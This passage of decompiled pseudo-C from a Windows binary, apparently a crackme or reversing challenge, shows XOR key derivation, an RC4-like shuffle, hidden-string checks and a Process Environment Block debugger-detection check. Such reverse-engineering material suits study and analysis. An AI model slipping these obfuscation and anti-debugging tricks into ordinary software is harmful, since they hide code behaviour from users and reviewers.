      local_6f = local_70 * 'm' + '9';
      local_6e = local_6f * 'm' + '9';
      local_6d = local_6e * 'm' + '9';
      local_6c = local_6d * 'm' + '9';
      local_6b = local_6c * 'm' + '9';
      local_6a = local_6b * 'm' + '9';
      local_69 = local_6a * 'm' + '9';
      local_68 = local_69 * 'm' + '9';
      local_67 = local_68 * 'm' + '9';
      local_66 = local_67 * 'm' + '9';
      local_65 = local_66 * 'm' + '9';
      local_64 = local_65 * 'm' + '9';
      local_63 = local_64 * 'm' + '9';
      local_62 = local_63 * 'm' + '9';
      local_61 = local_62 * 'm' + '9';
      local_60 = local_61 * 'm' + '9';
      local_5f = local_60 * 'm' + '9';
      local_5e = local_5f * 'm' + '9';
      local_5d = local_5e * 'm' + '9';
      local_5c = local_5d * 'm' + '9';
      local_5b = local_5c * 'm' + '9';
      local_5a = local_5b * 'm' + '9';
      local_59 = local_5a * 'm' + '9';
      FUN_140001b60(0x140046ff8,0x10,(longlong)&local_78,(undefined8 *)&local_58);
      if (((local_58 == 'T') && (local_57 == 'h')) && (local_56 == 'c')) {
        return 1;
      }
    }
  }
  return 0;
}


// Function: FUN_140002000

void FUN_140002000(byte *param_1,byte *param_2)

{
  byte bVar1;
  char cVar2;
  int iVar3;
  longlong lVar4;
  int iVar5;
  
  lVar4 = -1;
  do {
    lVar4 = lVar4 + 1;
  } while (param_1[lVar4] != 0);
  *param_2 = *param_1 ^ 0x30;
  iVar5 = (int)lVar4;
  param_2[1] = param_1[(int)(1 % (longlong)iVar5)] ^ 0x31;
  param_2[2] = param_1[(int)(2 % (longlong)iVar5)] ^ 0x32;
  param_2[3] = param_1[(int)(3 % (longlong)iVar5)] ^ 0x33;
  param_2[4] = param_1[(int)(4 % (longlong)iVar5)] ^ 0x34;
  param_2[5] = param_1[(int)(5 % (longlong)iVar5)] ^ 0x35;
  param_2[6] = param_1[(int)(6 % (longlong)iVar5)] ^ 0x36;
  param_2[7] = param_1[(int)(7 % (longlong)iVar5)] ^ 0x37;
  param_2[8] = param_1[(int)(8 % (longlong)iVar5)] ^ 0x38;
  param_2[9] = param_1[(int)(9 % (longlong)iVar5)] ^ 0x39;
  param_2[10] = param_1[(int)(10 % (longlong)iVar5)] ^ 0x41;
  param_2[0xb] = param_1[(int)(0xb % (longlong)iVar5)] ^ 0x42;
  param_2[0xc] = param_1[(int)(0xc % (longlong)iVar5)] ^ 0x43;
  param_2[0xd] = param_1[(int)(0xd % (longlong)iVar5)] ^ 0x44;
  param_2[0xe] = param_1[(int)(0xe % (longlong)iVar5)] ^ 0x45;
  param_2[0xf] = param_1[(int)(0xf % (longlong)iVar5)] ^ 0x46;
  param_2[0x10] = param_1[(int)(0x10 % (longlong)iVar5)] ^ 0x30;
  param_2[0x11] = param_1[(int)(0x11 % (longlong)iVar5)] ^ 0x31;
  param_2[0x12] = param_1[(int)(0x12 % (longlong)iVar5)] ^ 0x32;
  param_2[0x13] = param_1[(int)(0x13 % (longlong)iVar5)] ^ 0x33;
  param_2[0x14] = param_1[(int)(0x14 % (longlong)iVar5)] ^ 0x34;
  param_2[0x15] = param_1[(int)(0x15 % (longlong)iVar5)] ^ 0x35;
  param_2[0x16] = param_1[(int)(0x16 % (longlong)iVar5)] ^ 0x36;
  param_2[0x17] = param_1[(int)(0x17 % (longlong)iVar5)] ^ 0x37;
  param_2[0x18] = param_1[(int)(0x18 % (longlong)iVar5)] ^ 0x38;
  param_2[0x19] = param_1[(int)(0x19 % (longlong)iVar5)] ^ 0x39;
  param_2[0x1a] = param_1[(int)(0x1a % (longlong)iVar5)] ^ 0x41;
  param_2[0x1b] = param_1[(int)(0x1b % (longlong)iVar5)] ^ 0x42;
  param_2[0x1c] = param_1[(int)(0x1c % (longlong)iVar5)] ^ 0x43;
  param_2[0x1d] = param_1[(int)(0x1d % (longlong)iVar5)] ^ 0x44;
  param_2[0x1e] = param_1[(int)(0x1e % (longlong)iVar5)] ^ 0x45;
  param_2[0x1f] = param_1[(int)(0x1f % (longlong)iVar5)] ^ 0x46;
  iVar5 = 0;
  do {
    bVar1 = *param_2;
    iVar3 = 0;
    do {
      cVar2 = (char)iVar3;
      iVar3 = iVar3 + 1;
      bVar1 = (bVar1 >> 5 | bVar1 << 3) ^ (char)iVar5 + cVar2 * -0x62;
    } while (iVar3 < 1000);
    *param_2 = bVar1;
    iVar5 = iVar5 + 1;
    param_2 = param_2 + 1;
  } while (iVar5 < 0x20);
  return;
}


// Function: FUN_140002350

void FUN_140002350(byte *param_1,longlong param_2)

{
  uint uVar1;
  uint uVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  byte bVar12;
  byte bVar13;
  byte bVar14;
  byte local_res18;
  byte local_res20;
  byte local_48;
  byte local_47;
  
  local_res20 = param_1[1];
  bVar8 = param_1[3];
  bVar9 = param_1[4];
  bVar10 = param_1[5];
  bVar3 = param_1[6];
  bVar6 = param_1[7];
  bVar5 = param_1[8];
  bVar4 = param_1[9];
  bVar13 = param_1[10];
  bVar14 = param_1[0xb];
  bVar11 = param_1[0xc];
  bVar12 = param_1[0xd];
  local_48 = param_1[2];
  bVar7 = param_1[0xe];
  local_47 = param_1[0xf];
  uVar2 = 2;
  local_res18 = *param_1;
  do {
    uVar1 = uVar2 - 2 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    local_res18 = local_res18 ^ *(byte *)((int)uVar1 + param_2);
    local_res18 = (local_res18 >> 4 | local_res18 << 4) ^ 0xfe;
    uVar1 = uVar2 - 1 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    local_res20 = local_res20 ^ *(byte *)((int)uVar1 + param_2);
    local_res20 = (local_res20 >> 4 | local_res20 << 4) ^ 0xdc;
    local_48 = local_48 ^ *(byte *)((ulonglong)(uVar2 & 0x1f) + param_2);
    local_48 = (local_48 >> 4 | local_48 << 4) ^ 0xba;
    uVar1 = uVar2 + 1 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar8 = bVar8 ^ *(byte *)((int)uVar1 + param_2);
    bVar8 = (bVar8 >> 4 | bVar8 << 4) ^ 0x98;
    uVar1 = uVar2 + 2 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar9 = bVar9 ^ *(byte *)((int)uVar1 + param_2);
    bVar9 = (bVar9 >> 4 | bVar9 << 4) ^ 0x76;
    uVar1 = uVar2 + 3 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar10 = bVar10 ^ *(byte *)((int)uVar1 + param_2);
    bVar10 = (bVar10 >> 4 | bVar10 << 4) ^ 0x54;
    uVar1 = uVar2 + 4 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar3 = bVar3 ^ *(byte *)((int)uVar1 + param_2);
    bVar3 = (bVar3 >> 4 | bVar3 << 4) ^ 0x32;
    uVar1 = uVar2 + 5 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar6 = bVar6 ^ *(byte *)((int)uVar1 + param_2);
    bVar6 = (bVar6 >> 4 | bVar6 << 4) ^ 0x10;
    uVar1 = uVar2 + 6 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar5 = bVar5 ^ *(byte *)((int)uVar1 + param_2);
    bVar5 = (bVar5 >> 4 | bVar5 << 4) ^ 1;
    uVar1 = uVar2 + 7 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar4 = bVar4 ^ *(byte *)((int)uVar1 + param_2);
    bVar4 = (bVar4 >> 4 | bVar4 << 4) ^ 0x23;
    uVar1 = uVar2 + 8 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar13 = bVar13 ^ *(byte *)((int)uVar1 + param_2);
    bVar13 = (bVar13 >> 4 | bVar13 << 4) ^ 0x45;
    uVar1 = uVar2 + 9 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar14 = bVar14 ^ *(byte *)((int)uVar1 + param_2);
    bVar14 = (bVar14 >> 4 | bVar14 << 4) ^ 0x67;
    uVar1 = uVar2 + 10 & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar11 = bVar11 ^ *(byte *)((int)uVar1 + param_2);
    bVar11 = (bVar11 >> 4 | bVar11 << 4) ^ 0x89;
    uVar1 = uVar2 + 0xb & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar12 = bVar12 ^ *(byte *)((int)uVar1 + param_2);
    bVar12 = (bVar12 >> 4 | bVar12 << 4) ^ 0xab;
    uVar1 = uVar2 + 0xc & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    bVar7 = bVar7 ^ *(byte *)((int)uVar1 + param_2);
    bVar7 = (bVar7 >> 4 | bVar7 << 4) ^ 0xcd;
    uVar1 = uVar2 + 0xd & 0x8000001f;
    if ((int)uVar1 < 0) {
      uVar1 = (uVar1 - 1 | 0xffffffe0) + 1;
    }
    uVar2 = uVar2 + 0x10;
    local_47 = local_47 ^ *(byte *)((int)uVar1 + param_2);
    local_47 = (local_47 >> 4 | local_47 << 4) ^ 0xef;
  } while ((int)uVar2 < 0xe2);
  *param_1 = local_res18;
  param_1[1] = local_res20;
  param_1[2] = local_48;
  param_1[0xe] = bVar7;
  param_1[6] = bVar3;
  param_1[0xf] = local_47;
  param_1[3] = bVar8;
  param_1[4] = bVar9;
  param_1[5] = bVar10;
  param_1[7] = bVar6;
  param_1[8] = bVar5;
  param_1[9] = bVar4;
  param_1[10] = bVar13;
  param_1[0xb] = bVar14;
  param_1[0xc] = bVar11;
  param_1[0xd] = bVar12;
  return;
}


// Function: FUN_140002680

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

bool FUN_140002680(byte *param_1)

{
  longlong lVar1;
  longlong lVar2;
  longlong lVar3;
  char cVar4;
  uint uVar5;
  char *pcVar6;
  longlong lVar7;
  ulonglong uVar8;
  uint uVar9;
  uint uVar10;
  ulonglong uVar13;
  byte bVar14;
  uint uVar15;
  byte *pbVar16;
  char *pcVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  undefined1 auStack_f8 [48];
  uint local_c8 [16];
  byte local_88 [32];
  byte local_68 [64];
  ulonglong local_28;
  int iVar11;
  ulonglong uVar12;
  
  local_28 = DAT_14004b040 ^ (ulonglong)auStack_f8;
  FUN_140002000(param_1,local_88);
  uVar12 = 0;
  uVar10 = 0;
  pbVar16 = &DAT_140046f80;
  uVar8 = uVar12;
  do {
    uVar5 = (uint)uVar8;
    if (0x1f < (int)uVar5) break;
    bVar14 = *pbVar16;
    pbVar16 = pbVar16 + 1;
    lVar7 = (longlong)(int)uVar5;
    cVar4 = (char)uVar8;
    uVar5 = uVar5 + 1;
    uVar8 = (ulonglong)uVar5;
    *(byte *)((longlong)local_c8 + lVar7) = (bVar14 ^ 0x42) + cVar4;
  } while (*pbVar16 != 0);
  uVar9 = 0;
  uVar15 = 0;
  if ((int)uVar5 < 1) {
    return false;
  }
  if (0x1f < uVar5) {
    uVar22 = 0;
    uVar23 = 0;
    uVar24 = 0;
    uVar25 = 0;
    uVar18 = 0;
    uVar19 = 0;
    uVar20 = 0;
    uVar21 = 0;
    uVar9 = uVar5 & 0x8000001f;
    if ((int)uVar9 < 0) {
      uVar9 = (uVar9 - 1 | 0xffffffe0) + 1;
    }
    uVar8 = uVar12;
    uVar13 = uVar12;
    do {
      uVar15 = (int)uVar13 + 0x20;
      uVar13 = (ulonglong)uVar15;
      uVar22 = uVar22 ^ *(uint *)((longlong)local_c8 + uVar8);
      uVar23 = uVar23 ^ *(uint *)((longlong)local_c8 + uVar8 + 4);
      uVar24 = uVar24 ^ *(uint *)((longlong)local_c8 + uVar8 + 8);
      uVar25 = uVar25 ^ *(uint *)((longlong)local_c8 + uVar8 + 0xc);
      lVar7 = uVar8 + 0x10;
      lVar1 = uVar8 + 0x14;
      lVar2 = uVar8 + 0x18;
      lVar3 = uVar8 + 0x1c;
      uVar8 = uVar8 + 0x20;
      uVar18 = uVar18 ^ *(uint *)((longlong)local_c8 + lVar7);
      uVar19 = uVar19 ^ *(uint *)((longlong)local_c8 + lVar1);
      uVar20 = uVar20 ^ *(uint *)((longlong)local_c8 + lVar2);
      uVar21 = uVar21 ^ *(uint *)((longlong)local_c8 + lVar3);
    } while ((longlong)uVar8 < (longlong)(int)(uVar5 - uVar9));
    uVar9 = uVar18 ^ uVar22 ^ uVar20 ^ uVar24 ^ uVar19 ^ uVar23 ^ uVar21 ^ uVar25;
    uVar9 = uVar9 ^ uVar9 >> 0x10;
    uVar9 = uVar9 ^ uVar9 >> 8;
    bVar14 = (byte)uVar9;
    if ((int)uVar5 <= (int)uVar15) goto LAB_14000278d;
  }
  pbVar16 = (byte *)((longlong)local_c8 + (longlong)(int)uVar15);
  uVar8 = (ulonglong)(uVar5 - uVar15);
  do {
    bVar14 = (byte)uVar9 ^ *pbVar16;
    uVar9 = (uint)bVar14;
    pbVar16 = pbVar16 + 1;
    uVar8 = uVar8 - 1;
  } while (uVar8 != 0);
LAB_14000278d:
  if (bVar14 == 0) {
    return false;
  }
  if (DAT_14004cc38 != '\0') {
    pbVar16 = local_68;
    pcVar17 = &DAT_14004cc38;
    uVar8 = uVar12;
    uVar13 = uVar12;
    cVar4 = DAT_14004cc38;
    do {
      pcVar17 = pcVar17 + 1;
      pcVar6 = FUN_140006bcc(0x140047070,cVar4);
      if (pcVar6 != (char *)0x0) {
        uVar5 = (int)pcVar6 + 0xbffb8f90U | (int)uVar13 << 6;
        uVar13 = (ulonglong)uVar5;
        iVar11 = (int)uVar12;
        uVar10 = iVar11 + 6;
        uVar12 = (ulonglong)uVar10;
        if (7 < (int)uVar10) {
          uVar10 = iVar11 - 2;
          uVar12 = (ulonglong)uVar10;
          uVar8 = (ulonglong)((int)uVar8 + 1);
          *pbVar16 = (byte)((int)uVar5 >> ((byte)uVar10 & 0x1f));
          pbVar16 = pbVar16 + 1;
        }
      }
      uVar10 = (uint)uVar8;
      cVar4 = *pcVar17;
    } while (cVar4 != '\0');
  }
  FUN_140002350(local_68,(longlong)local_88);
  local_c8[0] = 0;
  local_c8[1] = 0;
  local_c8[2] = 0;
  local_c8[3] = 0;
  local_c8[4] = 0;
  local_c8[5] = 0;
  local_c8[6] = 0;
  local_c8[7] = 0;
  local_c8[8] = 0;
  local_c8[9] = 0;
  local_c8[10] = 0;
  local_c8[0xb] = 0;
  local_c8[0xc] = 0;
  local_c8[0xd] = 0;
  local_c8[0xe] = 0;
  local_c8[0xf] = 0;
  FUN_140001b60((longlong)local_68,uVar10,(longlong)local_88,(undefined8 *)local_c8);
  return (char)local_c8[0] == 'T';
}


// Function: FUN_1400028e0

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 FUN_1400028e0(void)

{
  int iVar1;
  int iVar2;
  short sVar3;
  short sVar4;
  short sVar5;
  char cVar6;
  char cVar10;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  uint uVar18;
  uint uVar19;
  int iVar20;
  ulonglong uVar21;
  int iVar22;
  uint *puVar23;
  longlong lVar24;
  undefined4 *puVar25;
  uint uVar26;
  uint uVar27;
  char *pcVar28;
  ulonglong uVar29;
  byte bVar30;
  short sVar31;
  short sVar32;
  uint uVar33;
  uint uVar36;
  uint uVar37;
  uint uVar38;
  short sVar39;
  uint uVar40;
  uint uVar43;
  uint uVar44;
  uint uVar45;
  char cVar7;
  char cVar8;
  char cVar9;
  char cVar11;
  char cVar12;
  char cVar13;
  undefined4 uVar34;
  undefined6 uVar35;
  undefined4 uVar41;
  undefined6 uVar42;
  
  uVar29 = 0;
  lVar24 = 4;
  _DAT_14004cc38 = _DAT_140047240 ^ _DAT_140046fb0;
  uRam000000014004cc3c = _UNK_140047244 ^ _UNK_140046fb4;
  uRam000000014004cc40 = _UNK_140047248 ^ _UNK_140046fb8;
  uRam000000014004cc44 = _UNK_14004724c ^ _UNK_140046fbc;
  _DAT_14004cc48 = _DAT_140047240 ^ _DAT_140046fc0;
  uRam000000014004cc4c = _UNK_140047244 ^ _UNK_140046fc4;
  uRam000000014004cc50 = _UNK_140047248 ^ _UNK_140046fc8;
  uRam000000014004cc54 = _UNK_14004724c ^ _UNK_140046fcc;
  uVar21 = uVar29;
  do {
    (&DAT_14004cc58)[uVar21] = (&DAT_140046fd0)[uVar21] ^ 0x43;
    uVar19 = _UNK_14004723c;
    uVar18 = _UNK_140047238;
    uVar27 = _UNK_140047234;
    uVar26 = _DAT_140047230;
    iVar17 = _UNK_14004722c;
    iVar16 = _UNK_140047228;
    iVar15 = _UNK_140047224;
    iVar14 = _DAT_140047220;
    lVar24 = lVar24 + -1;
    uVar21 = uVar21 + 1;
  } while (lVar24 != 0);
  DAT_14004cc5c = 0;
  puVar25 = &DAT_14004cd94;
  iVar22 = 8;
  do {
    iVar20 = iVar22 + -8;
    iVar1 = iVar22 + -4;
    iVar2 = iVar22 + 4;
    uVar33 = iVar20 + iVar14 & uVar26;
    uVar36 = iVar20 + iVar15 & uVar27;
    uVar37 = iVar20 + iVar16 & uVar18;
    uVar38 = iVar20 + iVar17 & uVar19;
    uVar40 = iVar1 + iVar14 & uVar26;
    uVar43 = iVar1 + iVar15 & uVar27;
    uVar44 = iVar1 + iVar16 & uVar18;
    uVar45 = iVar1 + iVar17 & uVar19;
    sVar3 = (short)uVar33;
    cVar6 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar33 - (0xff < sVar3);
    sVar3 = (short)(uVar33 >> 0x10);
    sVar31 = CONCAT11((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar33 >> 0x10) - (0xff < sVar3),cVar6)
    ;
    sVar3 = (short)uVar36;
    cVar7 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar36 - (0xff < sVar3);
    sVar3 = (short)(uVar36 >> 0x10);
    uVar34 = CONCAT13((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar36 >> 0x10) - (0xff < sVar3),
                      CONCAT12(cVar7,sVar31));
    sVar3 = (short)uVar37;
    cVar8 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar37 - (0xff < sVar3);
    sVar3 = (short)(uVar37 >> 0x10);
    uVar35 = CONCAT15((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar37 >> 0x10) - (0xff < sVar3),
                      CONCAT14(cVar8,uVar34));
    sVar3 = (short)uVar38;
    cVar9 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar38 - (0xff < sVar3);
    sVar5 = (short)(uVar38 >> 0x10);
    sVar3 = (short)uVar40;
    cVar10 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar40 - (0xff < sVar3);
    sVar3 = (short)(uVar40 >> 0x10);
    sVar39 = CONCAT11((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar40 >> 0x10) - (0xff < sVar3),cVar10
                     );
    sVar3 = (short)uVar43;
    cVar11 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar43 - (0xff < sVar3);
    sVar3 = (short)(uVar43 >> 0x10);
    uVar41 = CONCAT13((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar43 >> 0x10) - (0xff < sVar3),
                      CONCAT12(cVar11,sVar39));
    sVar3 = (short)uVar44;
    cVar12 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar44 - (0xff < sVar3);
    sVar3 = (short)(uVar44 >> 0x10);
    uVar42 = CONCAT15((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar44 >> 0x10) - (0xff < sVar3),
                      CONCAT14(cVar12,uVar41));
    sVar3 = (short)uVar45;
    cVar13 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar45 - (0xff < sVar3);
    sVar32 = (short)(uVar45 >> 0x10);
    sVar3 = (short)((uint)uVar34 >> 0x10);
    sVar4 = (short)((uint6)uVar35 >> 0x20);
    sVar5 = (short)(CONCAT17((0 < sVar5) * (sVar5 < 0x100) * (char)(uVar38 >> 0x10) - (0xff < sVar5)
                             ,CONCAT16(cVar9,uVar35)) >> 0x30);
    puVar25[-1] = CONCAT13((0 < sVar5) * (sVar5 < 0x100) * cVar9 - (0xff < sVar5),
                           CONCAT12((0 < sVar4) * (sVar4 < 0x100) * cVar8 - (0xff < sVar4),
                                    CONCAT11((0 < sVar3) * (sVar3 < 0x100) * cVar7 - (0xff < sVar3),
                                             (0 < sVar31) * (sVar31 < 0x100) * cVar6 -
                                             (0xff < sVar31))));
    sVar3 = (short)((uint)uVar41 >> 0x10);
    sVar4 = (short)((uint6)uVar42 >> 0x20);
    sVar5 = (short)(CONCAT17((0 < sVar32) * (sVar32 < 0x100) * (char)(uVar45 >> 0x10) -
                             (0xff < sVar32),CONCAT16(cVar13,uVar42)) >> 0x30);
    *puVar25 = CONCAT13((0 < sVar5) * (sVar5 < 0x100) * cVar13 - (0xff < sVar5),
                        CONCAT12((0 < sVar4) * (sVar4 < 0x100) * cVar12 - (0xff < sVar4),
                                 CONCAT11((0 < sVar3) * (sVar3 < 0x100) * cVar11 - (0xff < sVar3),
                                          (0 < sVar39) * (sVar39 < 0x100) * cVar10 - (0xff < sVar39)
                                         )));
    uVar33 = iVar22 + iVar14 & uVar26;
    uVar36 = iVar22 + iVar15 & uVar27;
    uVar37 = iVar22 + iVar16 & uVar18;
    uVar38 = iVar22 + iVar17 & uVar19;
    sVar3 = (short)uVar33;
    cVar6 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar33 - (0xff < sVar3);
    sVar3 = (short)(uVar33 >> 0x10);
    sVar32 = CONCAT11((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar33 >> 0x10) - (0xff < sVar3),cVar6)
    ;
    sVar3 = (short)uVar36;
    cVar7 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar36 - (0xff < sVar3);
    sVar3 = (short)(uVar36 >> 0x10);
    uVar34 = CONCAT13((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar36 >> 0x10) - (0xff < sVar3),
                      CONCAT12(cVar7,sVar32));
    sVar3 = (short)uVar37;
    cVar8 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar37 - (0xff < sVar3);
    sVar3 = (short)(uVar37 >> 0x10);
    uVar35 = CONCAT15((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar37 >> 0x10) - (0xff < sVar3),
                      CONCAT14(cVar8,uVar34));
    sVar3 = (short)uVar38;
    cVar9 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar38 - (0xff < sVar3);
    sVar5 = (short)(uVar38 >> 0x10);
    uVar33 = iVar2 + iVar14 & uVar26;
    uVar36 = iVar2 + iVar15 & uVar27;
    uVar37 = iVar2 + iVar16 & uVar18;
    uVar40 = iVar2 + iVar17 & uVar19;
    sVar3 = (short)((uint)uVar34 >> 0x10);
    sVar4 = (short)((uint6)uVar35 >> 0x20);
    sVar5 = (short)(CONCAT17((0 < sVar5) * (sVar5 < 0x100) * (char)(uVar38 >> 0x10) - (0xff < sVar5)
                             ,CONCAT16(cVar9,uVar35)) >> 0x30);
    puVar25[1] = CONCAT13((0 < sVar5) * (sVar5 < 0x100) * cVar9 - (0xff < sVar5),
                          CONCAT12((0 < sVar4) * (sVar4 < 0x100) * cVar8 - (0xff < sVar4),
                                   CONCAT11((0 < sVar3) * (sVar3 < 0x100) * cVar7 - (0xff < sVar3),
                                            (0 < sVar32) * (sVar32 < 0x100) * cVar6 -
                                            (0xff < sVar32))));
    iVar1 = iVar22 + 8;
    sVar3 = (short)uVar33;
    cVar6 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar33 - (0xff < sVar3);
    sVar3 = (short)(uVar33 >> 0x10);
    sVar32 = CONCAT11((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar33 >> 0x10) - (0xff < sVar3),cVar6)
    ;
    sVar3 = (short)uVar36;
    cVar7 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar36 - (0xff < sVar3);
    sVar3 = (short)(uVar36 >> 0x10);
    uVar34 = CONCAT13((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar36 >> 0x10) - (0xff < sVar3),
                      CONCAT12(cVar7,sVar32));
    sVar3 = (short)uVar37;
    cVar8 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar37 - (0xff < sVar3);
    sVar3 = (short)(uVar37 >> 0x10);
    uVar35 = CONCAT15((0 < sVar3) * (sVar3 < 0x100) * (char)(uVar37 >> 0x10) - (0xff < sVar3),
                      CONCAT14(cVar8,uVar34));
    sVar3 = (short)uVar40;
    cVar9 = (0 < sVar3) * (sVar3 < 0x100) * (char)uVar40 - (0xff < sVar3);
    sVar5 = (short)(uVar40 >> 0x10);
    sVar3 = (short)((uint)uVar34 >> 0x10);
    sVar4 = (short)((uint6)uVar35 >> 0x20);
    sVar5 = (short)(CONCAT17((0 < sVar5) * (sVar5 < 0x100) * (char)(uVar40 >> 0x10) - (0xff < sVar5)
                             ,CONCAT16(cVar9,uVar35)) >> 0x30);
    puVar25[2] = CONCAT13((0 < sVar5) * (sVar5 < 0x100) * cVar9 - (0xff < sVar5),
                          CONCAT12((0 < sVar4) * (sVar4 < 0x100) * cVar8 - (0xff < sVar4),
                                   CONCAT11((0 < sVar3) * (sVar3 < 0x100) * cVar7 - (0xff < sVar3),
                                            (0 < sVar32) * (sVar32 < 0x100) * cVar6 -
                                            (0xff < sVar32))));
    puVar25 = puVar25 + 4;
    iVar22 = iVar22 + 0x10;
  } while (iVar1 < 0x100);
  bVar30 = 0;
  uVar21 = uVar29;
  pcVar28 = &DAT_14004cd90;
  do {
    uVar26 = (uint)uVar21;
    cVar6 = *pcVar28;
    uVar27 = uVar26 + 1;
    uVar21 = (ulonglong)uVar27;
    bVar30 = bVar30 + (char)(DAT_14004bae0 >> (sbyte)((uVar26 & 3) << 3)) + cVar6;
    *pcVar28 = (&DAT_14004cd90)[bVar30];
    (&DAT_14004cd90)[bVar30] = cVar6;
    pcVar28 = pcVar28 + 1;
  } while ((int)uVar27 < 0x100);
  lVar24 = 0x10;
  puVar23 = &DAT_14004ce90;
  do {
    uVar26 = (uint)uVar29;
    uVar29 = (ulonglong)(uVar26 + 0x6a09e667);
    *puVar23 = DAT_14004bae0 ^ uVar26;
    lVar24 = lVar24 + -1;
    puVar23 = puVar23 + 1;
  } while (lVar24 != 0);
  DAT_14004bae0 = (DAT_14004bae0 | 0xcafe) - (DAT_14004bae0 & 0xcafe);
  if ((((DAT_14004bae4 & DAT_14004bae4 - 1) == DAT_14004bae4) && (1 < DAT_14004bae4)) &&
     ((DAT_14004bae4 & 1) != 0)) {
    FUN_140002680(&DAT_140046f80);
  }
  return 1;
}


// Function: FUN_140002b10

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

undefined8 FUN_140002b10(void)

{
  char cVar1;
  byte bVar2;
  uint uVar3;
  char *pcVar4;
  char *pcVar5;
  char *pcVar6;
  uint uVar7;
  undefined8 uVar8;
  longlong lVar9;
  undefined1 auStack_168 [32];
  char local_148;
  uint local_144;
  uint local_140;
  undefined8 local_138 [2];
  char local_128;
  char local_127 [271];
  ulonglong local_18;
  
  local_18 = DAT_14004b040 ^ (ulonglong)auStack_168;
  uVar7 = DAT_14004bad4 ^ 0x42;
  FUN_14001d600((undefined1 (*) [32])&local_128,0,0x104);
  pcVar5 = (char *)0x0;
  local_138[0] = 0;
  uVar8 = 0;
  if (uVar7 != 0x55) {
    lVar9 = 0;
    do {
      if (uVar7 == 0xaa) {
        return uVar8;
      }
      local_140 = DAT_14004badc;
      local_144 = uVar7 * 0x9e37;
      uVar3 = (DAT_14004badc ^ local_144) + (local_144 & DAT_14004badc) * 2;
      DAT_14004badc = uVar3;
      if (ProcessEnvironmentBlock != (void *)0x0) {
        local_148 = *(char *)((longlong)ProcessEnvironmentBlock + 2);
        local_140 = 0xbeef0002;
        if (local_148 != '\0') {
          local_140 = 0xdead0001;
        }
        DAT_14004badc = (local_140 | uVar3) - (local_140 & uVar3);
        local_144 = uVar3;
      }
      if (uVar7 == 6) {
        bVar2 = pcVar5[lVar9];
        pcVar4 = pcVar5 + lVar9;
        if (bVar2 != 0) {
          do {
            if (pcVar4[(longlong)local_138 - (longlong)pcVar5] == 0) break;
            if ((bVar2 | 0x20) != pcVar4[(longlong)local_138 - (longlong)pcVar5])
            goto LAB_140002d63;
            bVar2 = pcVar4[1];
            pcVar4 = pcVar4 + 1;
            lVar9 = lVar9 + 1;
          } while (bVar2 != 0);
        }
        if ((pcVar5[lVar9] == '\0') && (*(char *)((longlong)local_138 + lVar9) == '\0')) {
          uVar8 = 1;
          uVar7 = DAT_14004bad4 ^ 0xf0;
        }
        else {
LAB_140002d63:
          uVar7 = DAT_14004bad4 ^ 0xf;
          uVar8 = 0;
        }
      }
      else if (uVar7 == 0x14) {
        pcVar5 = &local_128;
